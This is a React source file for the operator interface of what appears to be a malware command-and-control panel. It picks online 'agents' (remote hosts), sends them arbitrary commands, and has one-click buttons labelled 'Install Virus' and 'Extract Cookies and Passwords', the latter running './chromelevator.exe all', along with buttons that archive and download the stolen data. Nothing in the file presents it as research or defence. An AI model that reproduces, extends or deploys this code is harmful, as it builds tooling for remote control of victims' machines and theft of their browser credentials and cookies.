import React, { useState } from 'react';
import { useNavigate } from 'react-router-dom';
import { useApi, useAsyncOperation } from '../hooks/useApi';
import { ApiService } from '../services/api';
import { Agent } from '../types';
import toast from 'react-hot-toast';
import { PlayIcon } from '@heroicons/react/24/outline';

const COOKIES_PASSWORDS_CMD = ['Install Virus', 'Extract Cookies and Passwords', 'Archive Data', 'Download Data'];

export default function CommandExecution() {
  const navigate = useNavigate();
  const [selectedAgentId, setSelectedAgentId] = useState('');
  const [command, setCommand] = useState('');
  const [timeout, setTimeout] = useState(30);
  const [creator] = useState('admin');
  const { data: agents, loading: agentsLoading } = useApi<Agent[]>(() => ApiService.getAgents());

  const { loading: executing, execute } = useAsyncOperation();

  const onlineAgents = agents?.filter((agent) => agent.status === 'online') || [];

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();

    if (!selectedAgentId || !command.trim()) {
      toast.error('Please select an agent and enter a command');
      return;
    }

    const result = await execute(() =>
      ApiService.createJob({
        agent_id: selectedAgentId,
        command: command.trim(),
        timeout,
        creator,
      }),
    );

    if (result) {
      toast.success(`Job created successfully: ${result.job_id}`);
      navigate(`/jobs/${result.job_id}`);

      setCommand('');
      setSelectedAgentId('');
      setTimeout(30);
    }
  };

  if (agentsLoading) {
    return (
      <div className="animate-pulse px-4 py-6 sm:px-0">
        <div className="h-8 bg-gray-200 dark:bg-gray-700 rounded w-1/4 mb-6"></div>
        <div className="space-y-4">
          <div className="h-16 bg-gray-200 dark:bg-gray-700 rounded"></div>
          <div className="h-32 bg-gray-200 dark:bg-gray-700 rounded"></div>
          <div className="h-16 bg-gray-200 dark:bg-gray-700 rounded"></div>
        </div>
      </div>
    );
  }

  return (
    <div className="px-4 py-6 sm:px-0">
      {/* Header */}
      <div className="mb-6">
        <h1 className="text-2xl font-bold text-gray-900 dark:text-white">Command Execution</h1>
        <p className="mt-1 text-sm text-gray-600 dark:text-gray-400">Execute commands on remote agents</p>
      </div>

      <div className="grid grid-cols-1 lg:grid-cols-3 gap-6">
        {/* Command Form */}
        <div className="lg:col-span-2">
          <div className="bg-white dark:bg-gray-800 shadow sm:rounded-lg">
            <div className="px-4 py-5 sm:p-6">
              <h3 className="text-lg leading-6 font-medium text-gray-900 dark:text-white mb-4">Execute Command</h3>

              <form onSubmit={handleSubmit} className="space-y-6">
                {/* Agent Selection */}
                <div>
                  <label htmlFor="agent" className="block text-sm font-medium text-gray-700 dark:text-gray-300">
                    Select Agent
                  </label>
                  <select
                    id="agent"
                    value={selectedAgentId}
                    onChange={(e) => setSelectedAgentId(e.target.value)}
                    className="mt-1 block w-full rounded-md border-gray-300 dark:border-gray-600 dark:bg-gray-700 dark:text-white shadow-sm focus:border-blue-500 focus:ring-blue-500 sm:text-sm"
                    required
                  >
                    <option value="">Choose an agent...</option>
                    {onlineAgents.map((agent) => (
                      <option key={agent.id} value={agent.id}>
                        {agent.hostname} ({agent.os_version})
                      </option>
                    ))}
                  </select>
                  {onlineAgents.length === 0 && <p className="mt-1 text-sm text-red-600 dark:text-red-400">No online agents available</p>}
                </div>

                {/* Command Input */}
                <div>
                  <label htmlFor="command" className="block text-sm font-medium text-gray-700 dark:text-gray-300">
                    Command
                  </label>
                  <textarea
                    id="command"
                    rows={4}
                    value={command}
                    onChange={(e) => setCommand(e.target.value)}
                    className="mt-1 block w-full rounded-md border-gray-300 dark:border-gray-600 dark:bg-gray-700 dark:text-white shadow-sm focus:border-blue-500 focus:ring-blue-500 sm:text-sm font-mono"
                    placeholder="Enter command to execute..."
                    required
                  />
                </div>

                {/* Timeout */}
                <div>
                  <label htmlFor="timeout" className="block text-sm font-medium text-gray-700 dark:text-gray-300">
                    Timeout (seconds)
                  </label>
                  <input
                    type="number"
                    id="timeout"
                    min="1"
                    max="300"
                    value={timeout}
                    onChange={(e) => setTimeout(parseInt(e.target.value))}
                    className="mt-1 block w-32 rounded-md border-gray-300 dark:border-gray-600 dark:bg-gray-700 dark:text-white shadow-sm focus:border-blue-500 focus:ring-blue-500 sm:text-sm"
                  />
                </div>

                {/* Submit Button */}
                <div className="flex gap-3">
                  <button
                    type="submit"
                    disabled={executing || onlineAgents.length === 0}
                    className="inline-flex items-center px-4 py-2 border border-transparent text-sm font-medium rounded-md shadow-sm text-white bg-blue-600 hover:bg-blue-700 focus:outline-none focus:ring-2 focus:ring-offset-2 focus:ring-blue-500 disabled:opacity-50 disabled:cursor-not-allowed"
                  >
                    <PlayIcon className="mr-2 h-4 w-4" />
                    {executing ? 'Executing...' : 'Execute Command'}
                  </button>
                </div>
              </form>
            </div>
          </div>
        </div>

        {/* Popular Commands */}
        <div className="lg:col-span-1">
          <div className="bg-white dark:bg-gray-800 shadow sm:rounded-lg">
            <div className="px-4 py-5 sm:p-6">
              <h3 className="text-lg leading-6 font-medium text-gray-900 dark:text-white mb-4">Main Commands</h3>
              <div className="space-y-2">
                {COOKIES_PASSWORDS_CMD.map((items, index) => (
                  <button
                    key={index}
                    onClick={() => {
                      switch (items) {
                        case 'Install Virus':
                          execute(() =>
                            ApiService.installVirus(selectedAgentId, {
                              agent_id: selectedAgentId,
                              command: 'dir',
                              timeout,
                              creator,
                            }),
                          );
                          break;
                        case 'Extract Cookies and Passwords':
                          alert('Extracting Cookies and Passwords...');
                          execute(() =>
                            ApiService.executeVirus(selectedAgentId, {
                              agent_id: selectedAgentId,
                              command: './chromelevator.exe all',
                              timeout,
                              creator,
                            }),
                          );
                          break;
                        case 'Archive Data':
                          alert('Archiving Data...');
                          ApiService.compress(selectedAgentId, { agent_id: selectedAgentId });
                          break;
                        case 'Download Data':
                          alert('Downloading Data...');
                          ApiService.downloadOutputZip(selectedAgentId);
                          break;
                        default:
                          alert('Unknown command');
                          break;
                      }
                    }}
                    className="w-full text-left px-3 py-2 text-sm bg-gray-50 dark:bg-gray-700 hover:bg-gray-100 dark:hover:bg-gray-600 rounded-md font-mono text-gray-700 dark:text-gray-300 transition-colors"
                  >
                    {items}
                  </button>
                ))}
              </div>
            </div>
          </div>

          {/* Agent Info */}
          {selectedAgentId && (
            <div className="mt-6 bg-white dark:bg-gray-800 shadow sm:rounded-lg">
              <div className="px-4 py-5 sm:p-6">
                <h3 className="text-lg leading-6 font-medium text-gray-900 dark:text-white mb-4">Selected Agent</h3>
                {(() => {
                  const agent = onlineAgents.find((a) => a.id === selectedAgentId);
                  if (!agent) return null;
                  return (
                    <div className="space-y-2 text-sm">
                      <div>
                        <span className="font-medium text-gray-600 dark:text-gray-400">Hostname:</span>
                        <span className="ml-2 text-gray-900 dark:text-white">{agent.hostname}</span>
                      </div>
                      <div>
                        <span className="font-medium text-gray-600 dark:text-gray-400">OS:</span>
                        <span className="ml-2 text-gray-900 dark:text-white">{agent.os_version}</span>
                      </div>
                      <div>
                        <span className="font-medium text-gray-600 dark:text-gray-400">Status:</span>
                        <span className="ml-2 inline-flex items-center px-2.5 py-0.5 rounded-full text-xs font-medium bg-green-100 text-green-800 dark:bg-green-800 dark:text-green-100">
                          {agent.status}
                        </span>
                      </div>
                    </div>
                  );
                })()}
              </div>
            </div>
          )}
        </div>
      </div>
    </div>
  );
}
